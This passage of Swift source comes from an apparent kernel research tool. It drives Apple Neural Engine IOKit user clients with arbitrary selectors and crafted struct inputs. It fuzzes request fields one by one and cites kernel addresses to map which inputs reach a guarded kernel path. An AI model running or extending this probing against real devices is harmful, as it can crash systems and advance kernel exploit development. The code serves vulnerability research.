        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "anecall: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anecall: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "anecall: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        func runCall(_ sIn: inout [UInt8]) -> UInt32 {
            var scalars = [UInt64](repeating: scalar0, count: max(si, 1))
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = scalars.withUnsafeBufferPointer { sp -> Int32 in
                sIn.withUnsafeBytes { src -> Int32 in
                    sOut.withUnsafeMutableBytes { dst -> Int32 in
                        call(conn, UInt32(sel),
                             si == 0 ? nil : sp.baseAddress,
                             UInt32(si),
                             src.baseAddress, st, &out, &soCnt,
                             dst.baseAddress, &stoCnt)
                    }
                }
            }
            return UInt32(bitPattern: kr)
        }

        var lines = [String(format: "anecall: %@ type %d sel %d shape si=%d st=%#x so=%d sos=%#x scalar0=%#llx uid=%d",
                            service, want, sel, si, st, soc, sos, scalar0, getuid())]
        var base = [UInt8](repeating: UInt8(fillVal & 0xff), count: max(st, 1))
        let krBase = runCall(&base)
        lines.append(String(format: "  baseline(fill=0x%02x) -> 0x%08x", fillVal & 0xff, krBase))
        if !sweep { return lines.joined(separator: "\n") + "\n" }

        var distinct = 0
        var off = 0
        while off + 4 <= st {
            var buf = [UInt8](repeating: 0, count: max(st, 1))
            buf[off]   = UInt8(fillVal & 0xff)
            buf[off+1] = UInt8((fillVal >> 8) & 0xff)
            buf[off+2] = UInt8((fillVal >> 16) & 0xff)
            buf[off+3] = UInt8((fillVal >> 24) & 0xff)
            let kr = runCall(&buf)
            if kr != krBase {
                distinct += 1
                if distinct <= 60 {
                    lines.append(String(format: "    +%#05x=0x%08x -> 0x%08x", off, fillVal, kr))
                }
            }
            off += 4
        }
        lines.append(String(format: "  sweep val=0x%08x distinct=%d / %d", fillVal, distinct, st / 4))
        return lines.joined(separator: "\n") + "\n"
    }

    /// `aneprobe svc= svc type= sel= si= st= so= sos= sc0= fill= set=..`
    /// One synchronous IOConnectCallMethod with fully explicit shape/size/type.
    /// Used to (a) map IOServiceOpen `type` -> userclient class, (b) determine
    /// whether the dispatcher enforces exact structure sizes, and (c) drive
    /// arbitrary-selector probes without the table-B shape table.
    private func cmdANEProbe(args: [String]) -> String {
        var service = "H1xANELoadBalancer"
        var want: UInt32 = 4
        var sel: UInt32 = 5
        var sic = 1
        var st = 0x828
        var soc = 0
        var sos = 0
        var sc0: UInt64 = 0
        var fill: UInt32 = 0
        var sets: [(Int, UInt64, Int)] = []
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound]); let v = String(a[r.upperBound...])
                switch k {
                case "svc": service = v
                case "sel": sel = UInt32(v) ?? sel
                case "type": want = UInt32(v) ?? want
                case "si": sic = Int(v) ?? sic
                case "st": st = Int(v, radix: 16) ?? st
                case "so": soc = Int(v) ?? soc
                case "sos": sos = Int(v, radix: 16) ?? sos
                case "sc0": sc0 = UInt64(v, radix: 16) ?? 0
                case "fill": fill = UInt32(v, radix: 16) ?? 0
                case "set":
                    for tok in v.split(separator: ",") {
                        let f = tok.split(separator: ":")
                        guard f.count >= 2, let off = Int(f[0], radix: 16),
                              let val = UInt64(f[1], radix: 16) else { continue }
                        let w = f.count >= 3 ? (Int(f[2]) ?? 4) : 4
                        sets.append((off, val, w))
                    }
                default: break
                }
            } else if !a.hasPrefix("-") {
                service = a
            }
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "aneprobe: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "aneprobe: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "aneprobe: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "aneprobe: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "aneprobe: open %@ type %d FAILED 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        var scalars = [UInt64](repeating: sc0, count: max(sic, 1))
        var buf = [UInt8](repeating: UInt8(fill & 0xff), count: max(st, 1))
        for (off, val, w) in sets where off + w <= st {
            for b in 0..<max(w, 1) where off + b < buf.count {
                buf[off + b] = UInt8((val >> (8 * UInt64(b))) & 0xff)
            }
        }
        var out = [UInt64](repeating: 0, count: max(soc, 1))
        var sOut = [UInt8](repeating: 0, count: max(sos, 1))
        var soCnt: UInt32 = UInt32(soc)
        var stoCnt = sos
        let kr = scalars.withUnsafeBufferPointer { sp -> Int32 in
            buf.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, sel,
                         sic == 0 ? nil : sp.baseAddress, UInt32(sic),
                         src.baseAddress, st, &out, &soCnt,
                         sos == 0 ? nil : dst.baseAddress, &stoCnt)
                }
            }
        }
        var lines = [String(format: "aneprobe: %@ sel %d type %d si=%d st=%#x so=%d sos=%#x uid=%d",
                            service, sel, want, sic, st, soc, sos, getuid())]
        lines.append(String(format: "  -> 0x%08x  (ret soCnt=%u stoCnt=%d)", UInt32(bitPattern: kr), soCnt, stoCnt))
        if soc > 0 {
            lines.append("  scalarOut=[" + out.map { String(format: "%#llx", $0) }.joined(separator: ",") + "]")
        }
        if sos > 0 {
            var hex = ""
            var i = 0
            while i < sos {
                let n = min(8, sos - i)
                var chunk = ""
                for j in 0..<n { chunk += String(format: "%02x", sOut[i + j]) }
                hex += String(format: " %@", chunk); i += n
            }
            lines.append("  structOut:" + hex)
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// `anecseq svc=NAME type=N sc0=HEX fill=HEX SEL...`
    /// Runs the listed selectors in order on ONE open connection, so kernel
    /// state set by one selector is visible to the next (unlike `anecall`,
    /// which opens a fresh client per invocation). Prints the kern_return after
    /// each call. Used to discover whether any selector registers the device/
    /// program that the B5 gate `0x89b2758` requires before PIBMI
    /// (`processInputBufferMappingInfo`) is reachable.
    private func cmdANECSeq(args: [String]) -> String {
        // Table B declared shapes (selector → si, st, so, sos).
        let shapes: [Int: (Int, Int, Int, Int)] = [
            0: (0, 0x88, 0, 0x88), 1: (0, 0, 0, 0), 2: (1, 0xc50, 0, 0x40),
            3: (0, 0x28, 0, 0), 4: (0, 0xc20, 0, 0), 5: (1, 0x828, 1, 0),
            6: (0, 0x828, 0, 0), 7: (0, 0x10, 0, 0x18), 8: (0, 0x20, 0, 0),
            9: (0, 0x208, 1, 0), 10: (1, 0, 0, 0),
        ]
        var service = "H1xANELoadBalancer"
        var want: UInt32 = 4
        var scalar0: UInt64 = 0
        var fillVal: UInt32 = 0
        // set=off:val:width,off:val:width,...  (all hex; off=byte offset in
        // structureInput, val=little-endian value, width in bytes 1/2/4/8).
        var sets: [(Int, UInt64, Int)] = []
        var loopSpec: (Int, Int, Int, Int)? = nil   // off, start, end, step
        var loopOff2: Int? = nil
        var wantDump: Int? = nil                    // hexdump first N bytes of structureOutput
        var sels: [Int] = []
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound])
                let v = String(a[r.upperBound...])
                switch k {
                case "svc": service = v
                case "type": want = UInt32(v) ?? want
                case "sc0": scalar0 = UInt64(v, radix: 16) ?? 0
                case "fill": fillVal = UInt32(v, radix: 16) ?? 0
                case "set":
                    for tok in v.split(separator: ",") {
                        let f = tok.split(separator: ":")
                        guard f.count >= 2,
                              let off = Int(f[0], radix: 16),
                              let val = UInt64(f[1], radix: 16) else { continue }
                        let w = f.count >= 3 ? (Int(f[2]) ?? 8) : 8
                        sets.append((off, val, w))
                    }
                case "loop":
                    let f = v.split(separator: ":")
                    if f.count >= 3, let o = Int(f[0], radix: 16),
                       let s0 = Int(f[1], radix: 16), let e0 = Int(f[2], radix: 16) {
                        let stp = f.count >= 4 ? (Int(f[3], radix: 16) ?? 1) : 1
                        loopSpec = (o, s0, e0, max(1, stp))
                    }
                case "loop2": loopOff2 = Int(v, radix: 16)
                case "dump": wantDump = Int(v, radix: 16)
                default: break
                }
            } else if let n = Int(a) {
                sels.append(n)
            } else {
                service = a
            }
        }
        guard !sels.isEmpty else { return "anecseq: no selectors (use svc=/type=/sc0=/fill= then SEL...)\n" }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anecseq: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "anecseq: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "anecseq: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anecseq: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "anecseq: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        func runSel(_ s: Int, extra: [(Int, UInt64, Int)] = []) -> (UInt32, String) {
            let key = s >= 16 ? s - 16 : s
            guard let sh = shapes[key] else { return (0xdeadbeef, "unknown shape") }
            let (si, st, soc, sos) = sh
            var scalars = [UInt64](repeating: scalar0, count: max(si, 1))
            var buf = [UInt8](repeating: UInt8(fillVal & 0xff), count: max(st, 1))
            for (off, val, w) in sets + extra where off + w <= st {
                for b in 0..<w {
                    buf[off + b] = UInt8((val >> (8 * UInt64(b))) & 0xff)
                }
            }
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = scalars.withUnsafeBufferPointer { sp -> Int32 in
                buf.withUnsafeBytes { src -> Int32 in
                    sOut.withUnsafeMutableBytes { dst -> Int32 in
                        call(conn, UInt32(s),
                             si == 0 ? nil : sp.baseAddress, UInt32(si),
                             src.baseAddress, st, &out, &soCnt,
                             dst.baseAddress, &stoCnt)
                    }
                }
            }
            var desc = String(format: "si=%d st=%#x so=%d", si, st, soc)
            if let dump = wantDump {
                var hex = ""
                var i = 0
                while i < dump && i < sOut.count {
                    let n = min(8, min(dump - i, sOut.count - i))
                    var chunk = ""
                    for j in 0..<n {
                        chunk += String(format: "%02x", sOut[i + j])
                    }
                    hex += String(format: " %@", chunk)
                    i += n
                }
                desc += " |out:" + hex
            }
            return (UInt32(bitPattern: kr), desc)
        }

        var lines = [String(format: "anecseq: %@ type %d uid=%d n=%d sc0=%#llx fill=%#x sets=%d",
                            service, want, getuid(), sels.count, scalar0, fillVal, sets.count)]
        var base: [Int: UInt32] = [:]
        for s in sels {
            let (kr, desc) = runSel(s)
            base[s] = kr
            lines.append(String(format: "  sel %d (%@) -> 0x%08x", s, desc, kr))
        }

        if let (loff, ls, le, lst) = loopSpec {
            var v = ls, n = 0, changes = 0
            while v <= le {
                let u = UInt64(UInt32(bitPattern: Int32(truncatingIfNeeded: v)))
                var ex: [(Int, UInt64, Int)] = [(loff, u, 8)]
                if let o2 = loopOff2 { ex.append((o2, u, 8)) }
                var row = String(format: "v=%#x:", v & 0xffff_ffff)
                var diff = false
                for s in sels {
                    let (kr, _) = runSel(s, extra: ex)
                    if kr != base[s] { diff = true; row += String(format: " sel%d=0x%08x", s, kr) }
                }
                if diff { changes += 1; if changes <= 80 { lines.append("  CHG " + row) } }
                n += 1
                v = v &+ lst
                if n > 100000 { break }
            }
            lines.append(String(format: "  loop off=%#x [%#x..%#x] step=%#x loop2=%d tested=%d changes=%d",
                                loff, ls, le, lst, loopOff2 ?? -1, n, changes))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// ANE_ProgramSendRequest must be driven ASYNC. Dispatch entry B2
    /// (`0xfffffff008a04638`, H1xANELoadBalancer sel 2, si=1 st=0xc50 sos=0x40)
    /// is the only static entry to the guard `processInputBufferMappingInfo`
    /// (`0xfffffff0089cef88`). Its two bail-outs log
    /// "Request pointer is NULL" / "asyncWakePort is NULL", so a plain
    /// synchronous IOConnectCallMethod can never take the slow path: the kernel
    /// only fills `IOExternalMethodArguments.asyncWakePort` (args+8) for an
    /// async trap. This drives it with IOConnectCallAsyncMethod using an
    /// allocated wake port, then sweeps the 0xc50 request struct one 4-byte
    /// field at a time (0xffffffff) and reports any kern_return that differs
    /// from the all-zero baseline — that difference is the reachability signal.
    ///
    /// `aneasync [SVC] [SEL] [TYPE]`                    single zeroed call
    /// `aneasync sweep [SVC] [SEL] [TYPE] [VAL]`        per-field sweep (VAL hex, default ffffffff)
    private func cmdANEAync(args: [String]) -> String {
        var rest = args
        var sweep = false
        if let i = rest.firstIndex(of: "sweep") { sweep = true; rest.remove(at: i) }
        let service = rest.count > 0 ? rest[0] : "H1xANELoadBalancer"
        let sel = UInt32(rest.count > 1 ? rest[1] : "2") ?? 2
        let want = UInt32(rest.count > 2 ? rest[2] : "1") ?? 1
        var sweepVal: UInt32 = 0xffff_ffff
        if rest.count > 3, let v = UInt32(rest[3], radix: 16) { sweepVal = v }
        let stIn = 0xc50
        let sos = 0x40

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "aneasync: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fAsync = dlsym(kit, "IOConnectCallAsyncMethod") else {
            return "aneasync: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias AsyncFn = @convention(c) (UInt32, UInt32, UInt32,
                                            UnsafeMutablePointer<UInt64>?, UInt32,
                                            UnsafePointer<UInt64>?, UInt32,
                                            UnsafeRawPointer?, Int,
                                            UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                                            UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let callAsync = unsafeBitCast(fAsync, to: AsyncFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "aneasync: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "aneasync: \(service) not present\n" }
        var conn: UInt32 = 0
        var okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "aneasync: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        // Receive port the kernel will send the async completion to.
        var wake: mach_port_t = 0
        let akr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &wake)
        if akr != KERN_SUCCESS || wake == 0 {
            return String(format: "aneasync: mach_port_allocate failed 0x%x\n", akr)
        }
        defer { _ = mach_port_deallocate(task, wake) }
        let ikr = mach_port_insert_right(task, wake, wake, mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))
        if ikr != KERN_SUCCESS {
            return String(format: "aneasync: mach_port_insert_right failed 0x%x\n", ikr)
        }

        func run(_ structBytes: inout [UInt8], _ inputVal: UInt64) -> Int32 {
            var input: [UInt64] = [inputVal]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var sOut = [UInt8](repeating: 0, count: sos)
            var sosCnt = sos
            var ref: UInt64 = 0x4142_4344_4546_4748
            return structBytes.withUnsafeBytes { (src: UnsafeRawBufferPointer) -> Int32 in
                out.withUnsafeMutableBufferPointer { ob in
                    sOut.withUnsafeMutableBytes { (dst: UnsafeMutableRawBufferPointer) -> Int32 in
                        callAsync(conn, sel, wake, &ref, 1, input, 1, src.baseAddress!, stIn,
                                  ob.baseAddress!, &soCnt, dst.baseAddress!, &sosCnt)
                    }
                }
            }
        }

        func drain() {
            let cap = 0x1000
            var buf = [UInt8](repeating: 0, count: cap)
            let r: kern_return_t = buf.withUnsafeMutableBytes { (b: UnsafeMutableRawBufferPointer) -> kern_return_t in
                guard let p = b.baseAddress?.assumingMemoryBound(to: mach_msg_header_t.self) else {
                    return KERN_FAILURE
                }
                p.pointee.msgh_size = mach_msg_size_t(cap)
                p.pointee.msgh_local_port = wake
                p.pointee.msgh_bits = 0
                let opts = mach_msg_option_t(MACH_RCV_MSG) | mach_msg_option_t(MACH_RCV_TIMEOUT)
                // 1 ms only: the completion never actually arrives (the method is
                // not flagged async in the dispatch table), so a full 300 ms wait
                // per call would make a 788-field sweep take ~4 minutes.
                return mach_msg(p, opts, 0, mach_msg_size_t(cap), wake,
                                mach_msg_timeout_t(1), mach_port_name_t(0))
            }
            _ = r
        }

        var zero = [UInt8](repeating: 0, count: stIn)
        let base = run(&zero, 0)
        drain()
        var lines = [String(format: "aneasync: %@ type %d sel %d uid=%d — baseline(0x%x zeros)=0x%08x",
                            service, want, sel, getuid(), stIn, UInt32(bitPattern: base))]
        if !sweep {
            let withScalar1 = run(&zero, 1)
            drain()
            lines.append(String(format: "  scalarIn=1 -> 0x%08x", UInt32(bitPattern: withScalar1)))
            return lines.joined(separator: "\n") + "\n"
        }
        var distinct = 0
        var off = 0
        while off + 4 <= stIn {
            var buf = [UInt8](repeating: 0, count: stIn)
            let v: UInt32 = sweepVal
            buf[off] = UInt8(v & 0xff)
            buf[off+1] = UInt8((v >> 8) & 0xff)
            buf[off+2] = UInt8((v >> 16) & 0xff)
            buf[off+3] = UInt8((v >> 24) & 0xff)
            let kr = run(&buf, 0)
            drain()
            if kr != base {
                distinct += 1
                lines.append(String(format: "  +%#05x=0x%08x -> 0x%08x", off, v, UInt32(bitPattern: kr)))
            }
            off += 4
        }
        // Flush any completions that were queued but not consumed inline.
        for _ in 0..<32 { drain() }
        lines.append(String(format: "  sweep val=0x%08x  distinct fields: %d / %d", sweepVal, distinct, stIn / 4))
        return lines.joined(separator: "\n") + "\n"
    }

    /// `aneprog` — full-shape async ANE request driver for the B2 path
    /// (`ANE_ProgramSendRequest`; dispatch table B @0x7dcfaf8 entry 2, handler
    /// `0x8a04638`, si=1 sti=0xc50 so=0 sto=0x40, allowAsync=1). Lets us set
    /// arbitrary bytes anywhere in the 0xc50 `structureInput` plus the
    /// scalarInput / asyncReference, then reports the kern_return and whether an
    /// async completion actually lands on the wake port.
    ///
    /// Kernel anchors (24A446):
    ///   `0x89c9870  ldr w8,[x25,#0x20]`   totInputBuffers  = request[0x20]
    ///   `0x89c9874  ldr w9,[x25,#0x81c]`  totOutputBuffers = request[0x81c]
    ///   both must be non-zero and (w8+w9) &lt; 0x100 or it logs
    ///   "ANE_ProgramSendRequest: Invalid number of i/o buffers" and returns
    ///   kIOReturnBadArgument.
    ///
    ///   aneprog [svc=NAME] [sel=N] [type=T] [st=HEX] [si=N] [so=N] [sos=HEX]
    ///           [sc=v,v,..] [ref=v,v,..] [set=off:val:width,..] [wait=MS]
    private func cmdANEProg(args: [String]) -> String {
        var service = "H1xANELoadBalancer"
        var sel: UInt32 = 2
        var want: UInt32 = 4
        var st = 0xc50
        var sic = 1
        var soc = 0
        var sos = 0x40
        var scVals: [UInt64] = []
        var refVals: [UInt64] = []
        var sets: [(Int, UInt64, Int)] = []
        var waitMs: Int32 = 60
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound]); let v = String(a[r.upperBound...])
                switch k {
                case "svc": service = v
                case "sel": sel = UInt32(v) ?? sel
                case "type": want = UInt32(v) ?? want
                case "st": st = Int(v, radix: 16) ?? st
                case "si": sic = Int(v) ?? sic
                case "so": soc = Int(v) ?? soc
                case "sos": sos = Int(v, radix: 16) ?? sos
                case "wait": waitMs = Int32(v) ?? waitMs
                case "sc": scVals = v.split(separator: ",").map { UInt64($0, radix: 16) ?? 0 }
                case "ref": refVals = v.split(separator: ",").map { UInt64($0, radix: 16) ?? 0 }
                case "set":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            let wdt = p.count >= 3 ? (Int(p[2]) ?? 4) : 4
                            sets.append((off, val, wdt))
                        }
                    }
                default: break
                }
            } else if !a.hasPrefix("-") {
                service = a
            }
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "aneprog: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fAsync = dlsym(kit, "IOConnectCallAsyncMethod") else {
            return "aneprog: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias AsyncFn = @convention(c) (UInt32, UInt32, UInt32,
                                            UnsafeMutablePointer<UInt64>?, UInt32,
                                            UnsafePointer<UInt64>?, UInt32,
                                            UnsafeRawPointer?, Int,
                                            UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                                            UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let callAsync = unsafeBitCast(fAsync, to: AsyncFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "aneprog: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "aneprog: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "aneprog: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        var wake: mach_port_t = 0
        let akr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &wake)
        if akr != KERN_SUCCESS || wake == 0 { return "aneprog: mach_port_allocate failed\n" }
        defer { _ = mach_port_deallocate(task, wake) }
        _ = mach_port_insert_right(task, wake, wake, mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))

        var buf = [UInt8](repeating: 0, count: max(st, 1))
        for (off, val, wdt) in sets {
            var v = val
            for b in 0..<max(wdt, 1) {
                let o = off + b
                if o >= 0 && o < buf.count { buf[o] = UInt8(v & 0xff) }
                v >>= 8
            }
        }
        var scalars = scVals
        while scalars.count < max(sic, 1) { scalars.append(0) }
        var refs = refVals
        while refs.count < 8 { refs.append(UInt64(refs.count)) }
        var out = [UInt64](repeating: 0, count: max(soc, 1))
        var soCnt: UInt32 = UInt32(soc)
        var sOut = [UInt8](repeating: 0, count: max(sos, 1))
        var sosCnt = sos
        let kr: Int32 = scalars.withUnsafeBufferPointer { sp in
            refs.withUnsafeBufferPointer { rp -> Int32 in
                buf.withUnsafeBytes { src -> Int32 in
                    out.withUnsafeMutableBufferPointer { ob -> Int32 in
                        sOut.withUnsafeMutableBytes { dst -> Int32 in
                            let rp2 = UnsafeMutablePointer(mutating: rp.baseAddress!)
                            return callAsync(conn, sel, wake, rp2, UInt32(refs.count),
                                             sp.baseAddress!, UInt32(sic), src.baseAddress!, st,
                                             ob.baseAddress!, &soCnt, dst.baseAddress!, &sosCnt)
                        }
                    }
                }
            }
        }
        var lines = [String(format: "aneprog: %@ sel %d type %d st=%#x si=%d so=%d sos=%#x uid=%d",
                            service, sel, want, st, sic, soc, sos, getuid())]
        lines.append(String(format: "  call -> 0x%08x  (scalars=%d refs=%d sets=%d)",
                            UInt32(bitPattern: kr), scalars.count, refs.count, sets.count))
        lines.append("  scalarOutCnt=\(soCnt) structOutCnt=\(sosCnt)")
        if soc > 0 {
            lines.append("  scalarOut=[" + out.map { String(format: "%#llx", $0) }.joined(separator: ",") + "]")
        }
        var got = 0
        for _ in 0..<4 {
            let cap = 0x1000
            var mb = [UInt8](repeating: 0, count: cap)
            let r: kern_return_t = mb.withUnsafeMutableBytes { (b: UnsafeMutableRawBufferPointer) -> kern_return_t in
                guard let p = b.baseAddress?.assumingMemoryBound(to: mach_msg_header_t.self) else { return KERN_FAILURE }
                p.pointee.msgh_size = mach_msg_size_t(cap)
                p.pointee.msgh_local_port = wake
                p.pointee.msgh_bits = 0
                let opts = mach_msg_option_t(MACH_RCV_MSG) | mach_msg_option_t(MACH_RCV_TIMEOUT)
                return mach_msg(p, opts, 0, mach_msg_size_t(cap), wake,
                                mach_msg_timeout_t(waitMs), mach_port_name_t(0))
            }
            if r == KERN_SUCCESS {
                got += 1
                let hdr = mb.withUnsafeBytes { $0.load(as: mach_msg_header_t.self) }
                let words = mb.withUnsafeBytes { raw -> String in
                    let n = min(10, raw.count / 4)
                    var s: [String] = []
                    for i in 0..<n { s.append(String(format: "%08x", raw.load(fromByteOffset: i * 4, as: UInt32.self))) }
                    return s.joined(separator: " ")
                }
                lines.append(String(format: "  completion #%d: id=0x%x size=%d bits=0x%x [%@]",
                                    got, hdr.msgh_id, Int(hdr.msgh_size), hdr.msgh_bits, words))
                break
            } else {
                break
            }
        }
        if got == 0 { lines.append("  no async completion within \(waitMs) ms") }
        if sos > 0 {
            let nz = sOut.enumerated().filter { $0.element != 0 }
            lines.append("  structureOut nonzero bytes: \(nz.count)")
            if !nz.isEmpty {
                lines.append("    first: " + nz.prefix(16).map { String(format: "+%#x=%02x", $0.offset, $0.element) }.joined(separator: " "))
            }
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// `anepdesc` — drive ANE_DoProgramCreate (table A sel 2) with real user
    /// descriptor pointers.
    ///
    ///   anepdesc [svc=NAME] [sel=N] [type=T] [dlen=HEX] [plen=HEX]
